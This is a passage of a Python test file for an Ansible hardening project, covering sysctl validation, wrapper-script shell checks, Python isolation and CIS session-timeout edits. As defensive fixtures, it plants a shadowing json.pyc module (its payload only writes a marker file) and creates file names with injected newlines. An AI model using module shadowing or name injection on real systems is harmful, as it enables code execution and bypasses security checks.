        shape = ''.join(pieces[pieces.index('^(') + 1:pieces.index(')\\Z')])
        self.assertEqual(shape, parser.VPN_STATUS_SHAPE.pattern)

    def test_sysctl_keys_are_strict_before_normalization(self):
        task = guard('roles/system/tasks/main.yml', 'Validate sysctl key and value format')
        base = {'system_is_container': False, 'csb_rhel': False, 'system_sysctl_extra_additional': {}}
        self.check(task, dict(base, system_sysctl_extra={'vm.mmap_min_addr': 65536, 'kernel.kptr_restrict': 2}), True)
        for name in ['vm.mmap_min_addr!', ' vm.mmap_min_addr', 'vm.mmap_min_addr ', 'vm.mmap_min_addé', 'vm.mmap_min_addr\u200b', 'kernel.kptr_restrict ', 'kernel.kptr_restrict!', 'Vm.mmap_min_addr', 'vm..mmap_min_addr', 'vm/mmap_min_addr']:
            with self.subTest(name=name):
                self.check(task, dict(base, system_sysctl_extra={name: 0}), False)

    def test_sysctl_template_fails_on_a_key_it_would_have_stripped(self):
        template = str(ROOT / 'roles/system/templates/sysctl-hardening.conf.j2')
        for name, accepted in [('vm.mmap_min_addr', True), ('-vm.swappiness', True)] + [(n, False) for n in ['vm.mmap_min_addr!', ' vm.mmap_min_addr', 'vm.mmap_min_addr ', 'vm.mmap_min_addé', 'vm.mmap_min_addr\u200b', 'kernel.kptr_restrict ', 'kernel.kptr_restrict!', 'Vm.mmap_min_addr', 'vm..mmap_min_addr', 'vm/mmap_min_addr']]:
            with self.subTest(name=name):
                task = {'ansible.builtin.debug': {'msg': "{{ lookup('ansible.builtin.template', '%s') }}" % template}}
                self.check(task, {'system_sysctl_hardening': {'kernel.kptr_restrict': 2, name: 4096}}, accepted)

    def test_mmap_min_addr_floor(self):
        task = guard('roles/system/tasks/main.yml', 'Refuse vm.mmap_min_addr below 4096')
        base = {'system_is_container': False, 'csb_rhel': False, 'system_sysctl_extra_additional': {}}
        for extra, accepted in [({'vm.swappiness': 10}, True), ({'vm.mmap_min_addr': 65536}, True),
                                ({'vm.mmap_min_addr': 0}, False), ({'-vm/mmap_min_addr': '0'}, False),
                                ({'vm..mmap_min_addr': 4095}, False), ({'vm.mmap_min_addr': 'x'}, False),
                                ({'--vm.mmap_min_addr': 0}, False)]:
            with self.subTest(extra=extra):
                self.check(task, dict(base, system_sysctl_extra=extra), accepted)


class WrapperBashTests(unittest.TestCase):
    """verify-ansible-args.sh sets IFS=$'\\n\\t'; under bash 3.2 "${arr[@]:N}" then joins into one word."""

    source = (ROOT / 'scripts/verify-ansible-args.sh').read_text()

    def test_no_array_slices(self):
        self.assertNotIn('[@]:', ''.join(l.split('#')[0] for l in self.source.splitlines()))

    def test_run_log_keeps_every_argument_separate(self):
        begin = self.source.index('args=("$@")')
        end = self.source.index('    if [[ ! "$_run_log_name"', begin)
        body = self.source[begin:end] + 'fi\nprintf "[%s]" "${args[@]}"\n'
        out = subprocess.run(['bash', '-c', "set -euo pipefail; IFS=$'\\n\\t'\n" + body, 'w',
                              '--run-log=x', 'ansible-playbook', '--syntax-check', '-i', 'y'],
                             capture_output=True, text=True, timeout=30)
        self.assertEqual(out.stdout, '[ansible-playbook][--syntax-check][-i][y]', out.stderr)

    def test_old_or_non_bash_shells_are_refused_before_any_scan(self):
        gate = self.source.index('BASH_VERSINFO')
        self.assertLess(gate, self.source.index('IFS='))
        self.assertLess(gate, self.source.index('args=("$@")'))
        old_bash = Path('/bin/bash')
        version = subprocess.run([str(old_bash), '-c', 'echo ${BASH_VERSINFO[0]}'], capture_output=True,
                                 text=True).stdout.strip() if old_bash.exists() else ''
        if version.isdigit() and int(version) < 4:  # macOS: the real wrapper under the system bash
            out = subprocess.run([str(old_bash), str(ROOT / 'scripts/verify-ansible-args.sh'), 'ansible-playbook',
                                  '--syntax-check', '-i', 'x', 'site.yml'], capture_output=True, text=True, timeout=30)
            self.assertEqual(out.returncode, 125)  # pre-exec refusal: make records no attempt
            self.assertIn('needs bash 4 or later', out.stderr)


class IsolatedPythonTests(unittest.TestCase):
    """A sourceless scripts/json.pyc would shadow the stdlib json for any Python run without -I from scripts/."""
    check = InputGuardTests.check

    def test_planted_json_bytecode_does_not_run_in_the_config_guard(self):
        import py_compile
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / 'scripts').mkdir()
            shutil.copy2(ROOT / 'scripts/parse-config.py', root / 'scripts/parse-config.py')
            # the --policy step reads the wrapper's protected-key list
            shutil.copy2(ROOT / 'scripts/verify-ansible-args.sh', root / 'scripts/verify-ansible-args.sh')
            shutil.copy2(ROOT / 'scripts/secret-vars.json', root / 'scripts/secret-vars.json')
            # and the tracked baseline variables
            (root / 'group_vars/all').mkdir(parents=True)
            for name in ('vars.yml', 'rollout.yml'):
                if (ROOT / 'group_vars/all' / name).exists():
                    shutil.copy2(ROOT / 'group_vars/all' / name, root / 'group_vars/all' / name)
            marker = root / 'PLANTED'
            evil = root / 'evil_json.py'
            evil.write_text(f"open({str(marker)!r}, 'w').write('planted')\n"
                            "def dumps(*args, **kwargs):\n    return '{}'\n")
            py_compile.compile(str(evil), cfile=str(root / 'scripts/json.pyc'), doraise=True)
            (root / 'config.yml').write_text('profile: work\n')
            (root / 'play.yml').write_text(yaml.safe_dump([{
                'hosts': 'localhost', 'gather_facts': False,
                'tasks': [{'ansible.builtin.include_tasks': str(ROOT / 'common/tasks/config_ssti_guard.yml')},
                          {'ansible.builtin.assert': {'that': "_pf_config_raw.profile == 'work'"}}]}]))
            env = dict(os.environ, ANSIBLE_VAULT_PASSWORD_FILE=str(ROOT / 'scripts/vault-pass-ci.sh'))
            env.pop('MOLECULE_PROJECT_DIRECTORY', None)
            result = subprocess.run([str(ANSIBLE), '-i', 'localhost,', '-c', 'local', str(root / 'play.yml')], cwd=root,
                                    env=env, capture_output=True, text=True, timeout=TEST_TIMEOUT)
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            self.assertFalse(marker.exists(), 'parse-config.py imported the planted scripts/json.pyc')

    def test_every_python_command_in_the_tasks_is_isolated(self):
        """SECURITY.md: every Python call in tasks runs with -I, so no module in the working directory is imported.
        It sees `argv` calls, the only form in use: a `cmd:` or `shell:` one would pass unseen."""
        found = []

        def walk(tasks, path):
            for task in tasks or []:
                for key in ('tasks', 'pre_tasks', 'post_tasks', 'block', 'rescue', 'always'):
                    walk(task.get(key), path)
                command = task.get('ansible.builtin.command')
                argv = command.get('argv') if isinstance(command, dict) else None
                # a list, or a template that builds one: [<python>, '-I', '-c', lookup(...)]
                words = argv if isinstance(argv, list) else str(argv or '').split(", '-c'")[:1]
                if words and words[0] in ('/usr/bin/pkill', '/usr/bin/pgrep'):
                    continue  # its pattern names processes, Python ones included
                at = next((i for i, word in enumerate(words) if 'python' in word), None)
                if at is None:
                    continue
                found.append(path)
                with self.subTest(path=str(path.relative_to(ROOT)), task=task.get('name')):
                    if isinstance(argv, list):
                        self.assertEqual(words[at + 1], '-I')
                    else:
                        self.assertTrue(words[at].endswith(", '-I'"), words[at])
        for pattern in ('roles/*/tasks/*.yml', 'roles/*/handlers/*.yml', 'common/tasks/*.yml', 'site.yml', 'pre-flight.yml'):
            for path in sorted(ROOT.glob(pattern)):
                walk(yaml.safe_load(path.read_text()), path)
        self.assertGreater(len(found), 20)

    def test_wrapper_sets_safe_path(self):
        source = (ROOT / 'scripts/verify-ansible-args.sh').read_text()
        self.assertRegex(source, r'(?m)^export PYTHONNOUSERSITE=1 PYTHONDONTWRITEBYTECODE=1 PYTHONSAFEPATH=1$')
        self.assertIn('"$_py" -I "${_repo_root}/scripts/rollout.py"', source)


class SessionTimeoutTests(unittest.TestCase):
    check = InputGuardTests.check
    fixed = ('# Ansible managed — do not edit\n'
             '# Auto-logout after 10 minutes of inactivity (CIS 5.5.5 requires <=900s)\n'
             'readonly TMOUT=600\nexport TMOUT\n')
    script = ('# Ansible managed — do not edit\n'
              '# Auto-logout after inactivity (CIS 5.5.5 requires <=900s). Override system_tmout in config.yml.\n'
              'readonly TMOUT=300\nexport TMOUT\n')
    legacy = 'readonly TMOUT=300  # CIS 5.5.5\nexport TMOUT  # CIS 5.5.5\n'
    begin = '# BEGIN ANSIBLE MANAGED BLOCK: CIS 5.5.5 session timeout\n'
    end = '# END ANSIBLE MANAGED BLOCK: CIS 5.5.5 session timeout\n'
    old_block = begin + legacy + end
    block = begin + 'case $- in *i*)\n' + legacy + ';;\nesac\n' + end
    old_zline = 'typeset -xr TMOUT=300  # CIS 5.5.5\n'
    zline = '[[ ${(t)TMOUT-} == *readonly* ]] ||\n' + old_zline

    def setUp(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.root = Path(directory.name)
        self.directory = self.root / 'profile.d'
        self.directory.mkdir()
        self.profile = self.directory / 'tmout.sh'
        self.bash = self.root / 'bash.bashrc'
        self.zsh = self.root / 'zshrc'
        # Only fixture files, never the host's startup scripts or the zsh install.
        source = (ROOT / 'roles/system/tasks/session_timeout.yml').read_text()
        tasks = yaml.safe_load(source.replace('/etc/', f'{self.root}/'))
        start = next(i for i, t in enumerate(tasks) if t['name'].startswith('Assert system_tmout'))
        self.scans = tasks[:start]
        self.edits = [t for t in tasks[start:] if 'ansible.builtin.dnf' not in t]

    def scan(self, rpm='exit 0', *, accepted=False, csb=False, debian=False, whitelist=()):
        stub = self.root / 'rpm'
        stub.write_text('#!/bin/sh\n' + rpm + '\n')
        stub.chmod(0o755)
        return self.check(self.scans, {
            'is_dnf': not debian, 'is_apt': debian, 'system_is_container': False, 'csb_detected': csb, 'csb_rhel': csb,
            'system_profiled_whitelist': list(whitelist), 'system_csb_profiled_whitelist': [],
        }, accepted, env={'PATH': f'{self.root}:' + os.environ['PATH']})

    def test_profile_d_counts_links_and_preserves_whole_names(self):
        scripts = self.root / 'scripts'
        self.directory.rename(scripts)
        self.directory.symlink_to(scripts)
        (scripts / 'dir.d').mkdir()
        (scripts / 'linked.sh').symlink_to('/nonexistent')
        names = ['evil\nowned.sh', 'evil\rowned.sh', 'a\u2028owned.sh', 'evil?owned.sh', 'local\r']
        for name in names:
            (scripts / name).touch()
        rpm = '[ "$1" = -q ] && exit 0\nprintf "file %s is not owned by any package\\n" "$2"\nexit 1'
        self.scan(rpm, whitelist=names + ['linked.sh'], accepted=True)
        self.scan(rpm, whitelist=['owned.sh', 'local', 'evil?owned.sh', 'a?owned.sh', 'linked.sh'])
        for debian in (False, True):
            self.assertIn('linked.sh', self.scan(rpm, whitelist=names, debian=debian))

    def test_profile_d_rpm_database_failure(self):
        self.assertIn('Cannot verify', self.scan('exit 1'))
        self.assertIn('WARNING', self.scan('exit 1', csb=True, accepted=True))

    def test_profile_d_rpm_file_query_failure(self):
        self.profile.touch()
        for rc in (1, 2):
            with self.subTest(rc=rc):
                self.assertIn('Cannot verify', self.scan(f'[ "$1" = -q ] && exit 0\nexit {rc}', whitelist=['tmout.sh']))

    def test_profile_d_rpm_stderr_even_on_success(self):
        self.profile.touch()
        for flag in ('-q', '-qf'):
            with self.subTest(flag=flag):
                self.assertIn('Cannot verify', self.scan(f'[ "$1" = {flag} ] && echo warning >&2\nexit 0'))

    def test_profile_d_must_be_a_readable_directory(self):
        if os.geteuid() != 0:
            self.directory.chmod(0o111)
            self.assertIn('Cannot verify', self.scan())
            self.directory.chmod(0o755)
        self.directory.rmdir()
        self.directory.touch()
        for debian in (False, True):
            with self.subTest(debian=debian):
                self.assertIn('Cannot verify', self.scan(debian=debian))

    def edit(self, seconds=300, *, debian=False, accepted=True):
        return self.check(self.edits, {
            'is_apt': debian, 'is_dnf': not debian, 'csb_rhel': False, 'system_is_container': False,
            'system_tmout': seconds, 'ansible_managed': 'Ansible managed — do not edit',
            'role_path': str(ROOT / 'roles/system'),
        }, accepted)

    def kept(self, path, content, output):
        self.assertEqual(path.read_text(), content)
        self.assertIn(f'WARNING: keeping unmanaged {path}', output)

    def test_tmout_range_before_edits(self):
        from ansible.template import Templar, trust_as_template
        preflight = guard('common/tasks/pre_flight_checks.yml', 'Assert system_tmout')
        for task in (preflight, self.edits[0]):
            for value, valid in (('', False), (False, False), (True, False), (-1, False), (901, False),
                                 ('901', False), ('1\n', False), (1.5, False), (0, True), ('0', True),
                                 ('9' * 5000, False), ('0600', True), ('0900', True), (900, True)):
                with self.subTest(task=task['name'], value=value):
                    renderer = Templar(variables={'system_tmout': value})
                    checks = task['ansible.builtin.assert']['that']
                    self.assertEqual(all(renderer.evaluate_conditional(trust_as_template(expr)) for expr in checks), valid)

    def test_tmout_exact_historical_forms(self):
        self.profile.write_text(self.script.replace('readonly ', ''))
        self.zsh.write_text('TMOUT=600; export TMOUT  # CIS 5.5.5\n')
        self.edit()
        self.assertEqual(self.profile.read_text(), self.script)
        self.assertEqual(self.zsh.read_text(), self.zline)
        self.edit(0)
        self.assertFalse(self.profile.exists())
        self.assertEqual(self.zsh.read_text(), '')

    @unittest.skipUnless(shutil.which('zsh'), 'zsh is not installed')
    def test_tmout_zsh_after_readonly_profile(self):
        tail = 'print reached\n'
        self.zsh.write_text(self.old_zline + tail)
        self.edit()
        for setup, expected in (('source "$1"', 300), ('typeset -xr TMOUT=480', 480), ('TMOUT=600', 300)):
            with self.subTest(setup=setup):
                result = subprocess.run(
                    ['zsh', '-fc', setup + '; source "$2"; print -r -- "$TMOUT ${(t)TMOUT}"', 'zsh', self.profile, self.zsh],
                    env={}, capture_output=True, text=True, timeout=TEST_TIMEOUT,
                )
                self.assertEqual(result.stderr, '')
                self.assertEqual(result.returncode, 0)
                self.assertEqual(result.stdout, f'reached\n{expected} scalar-readonly-export\n')
        self.assertEqual(self.zsh.read_text(), self.zline + tail)
        self.assertIn('changed=0', self.edit())

    def test_tmout_only_positive_decimal_seconds(self):
        for n in ('0', '0300'):
            with self.subTest(n=n):
                script, line = (s.replace('300', n) for s in (self.script, self.zline))
                self.profile.write_text(script)
                self.zsh.write_text(line)
                output = self.edit()
                self.kept(self.profile, script, output)
                self.kept(self.zsh, line, output)

    def test_tmout_only_whole_unedited_profiles(self):
        for text in (self.fixed.replace('600', '480'), self.fixed.replace('readonly ', ''), self.script + '# local\n'):
            with self.subTest(text=text):
                self.profile.write_text(text)
                self.kept(self.profile, text, self.edit(0))

    def test_tmout_non_comment_mentions_block_new_assignments(self):
        local = 'if interactive; then export TMOUT=480; fi\n'
        self.profile.write_text(local)
        self.zsh.write_text(local)
        self.kept(self.zsh, local, self.edit())
        output = self.edit(debian=True)
        self.kept(self.profile, local, output)
        self.assertFalse(self.bash.exists())

    def test_tmout_comments_do_not_block_assignment(self):
        self.zsh.write_text('  # TMOUT is optional\n')
        self.edit()
        self.assertEqual(self.zsh.read_text(), '  # TMOUT is optional\n' + self.zline)

    def test_tmout_preserves_non_utf8_bytes(self):
        local = b'# caf\xe9\n'
        self.zsh.write_bytes(local)
        self.edit()
        self.assertEqual(self.zsh.read_bytes(), local + self.zline.encode())

    def test_tmout_marker_mentioned_in_comment(self):
        comment = '# Example: ' + self.begin
        self.bash.write_text(comment + self.old_block)
        self.edit(0, debian=True)
        self.assertEqual(self.bash.read_text(), comment)

    def test_tmout_local_bash_policy_prevents_migration(self):
        self.profile.write_text(self.fixed)
        local = 'declare -rx TMOUT=480\nexport TMOUT  # CIS 5.5.5\n'
        self.bash.write_text(local)
        self.kept(self.bash, local, self.edit(debian=True))
        self.assertEqual(self.profile.read_text(), self.fixed)
        self.kept(self.bash, local, self.edit(0, debian=True))

    def test_tmout_malformed_or_edited_block_is_never_touched(self):
        for seconds, text in ((0, self.begin + self.legacy), (0, self.end + self.legacy + self.begin),
                              (0, self.block * 2), (0, self.block.replace('300', '0300')),
                              (300, self.block.replace('readonly', 'declare -r'))):
            with self.subTest(seconds=seconds, text=text):
                self.bash.write_text(text)
                self.kept(self.bash, text, self.edit(seconds, debian=True))

    def test_tmout_debian_migration_and_disable(self):
        self.profile.write_text(self.fixed)
        self.bash.write_text('# defaults\n' + self.legacy.replace('300', '600') + '# end\n')
        self.bash.chmod(0o644)
        self.edit(debian=True)
        self.assertFalse(self.profile.exists())
        self.assertEqual((self.root / 'zsh/zshrc').read_text(), self.zline)
        self.assertEqual(self.bash.read_text(), self.block + '# defaults\n# end\n')
        self.assertEqual(self.bash.stat().st_mode & 0o777, 0o644)
        self.assertIn('changed=0', self.edit(debian=True))
        self.edit(0, debian=True)
        self.assertEqual(self.bash.read_text(), '# defaults\n# end\n')

    def test_tmout_debian_precedes_returns_only_in_interactive_bash(self):
        for early, old in (('[ -n "$SSH_CONNECTION" ] && return\n', ''), ('return 0\n', self.old_block)):
            with self.subTest(early=early):
                self.profile.write_text(self.fixed)
                self.bash.write_text(early + old + '# end\n')
                self.bash.chmod(0o644)
                self.edit(debian=True)
                for flags, expected in (('-ic', '300'), ('-c', 'unset')):
                    result = subprocess.run(
                        ['bash', '--noprofile', '--norc', flags, 'source "$1"; echo "${TMOUT-unset}"', 'bash', self.bash],
                        env=SSH_ENV, capture_output=True, text=True, check=True, timeout=TEST_TIMEOUT,
                    )
                    self.assertEqual(result.stdout.strip(), expected)
                self.assertFalse(self.profile.exists())
                self.assertEqual(self.bash.read_text(), self.block + early + '# end\n')
                self.assertIn('changed=0', self.edit(debian=True))

    def test_tmout_debian_keeps_profile_if_bashrc_not_world_readable(self):
        self.profile.write_text(self.fixed)
        self.bash.touch()
        self.bash.chmod(0o640)
        self.assertIn(f'WARNING: {self.bash} is not world-readable', self.edit(debian=True))
        self.assertEqual(self.profile.read_text(), self.fixed)
        self.assertEqual(self.bash.stat().st_mode & 0o777, 0o640)

    def test_tmout_failed_replacement_keeps_both_old_timeouts(self):
        self.profile.write_text(self.fixed)
        self.bash.write_text(self.legacy)
        self.bash.chmod(0o644)
        copy = next(t['ansible.builtin.copy'] for t in self.edits[-1]['block'] if 'ansible.builtin.copy' in t)
        copy['validate'] = '/bin/false %s'
        self.edit(debian=True, accepted=False)
        self.assertEqual(self.profile.read_text(), self.fixed)
        self.assertEqual(self.bash.read_text(), self.legacy)

    def test_tmout_disable_only_removes_owned_lines(self):
        self.assertIn('changed=0', self.edit(0, debian=True))
        local = 'TMOUT=480 # local policy\n'
        self.bash.write_text(local + self.legacy)
        self.kept(self.bash, local, self.edit(0, debian=True))
        self.zsh.write_text(self.old_zline + self.zline + local)
        self.kept(self.zsh, local, self.edit(0))

    def test_tmout_modes_and_readability_warning(self):
        self.edit()
        for path in (self.profile, self.zsh):
            self.assertEqual(path.stat().st_mode & 0o777, 0o644)
            path.chmod(0o640)
        output = self.edit(600)
        for path in (self.profile, self.zsh):
            self.assertEqual(path.stat().st_mode & 0o777, 0o640)
            self.assertIn(f'WARNING: {path} is not world-readable', output)


if __name__ == '__main__':
    unittest.main()
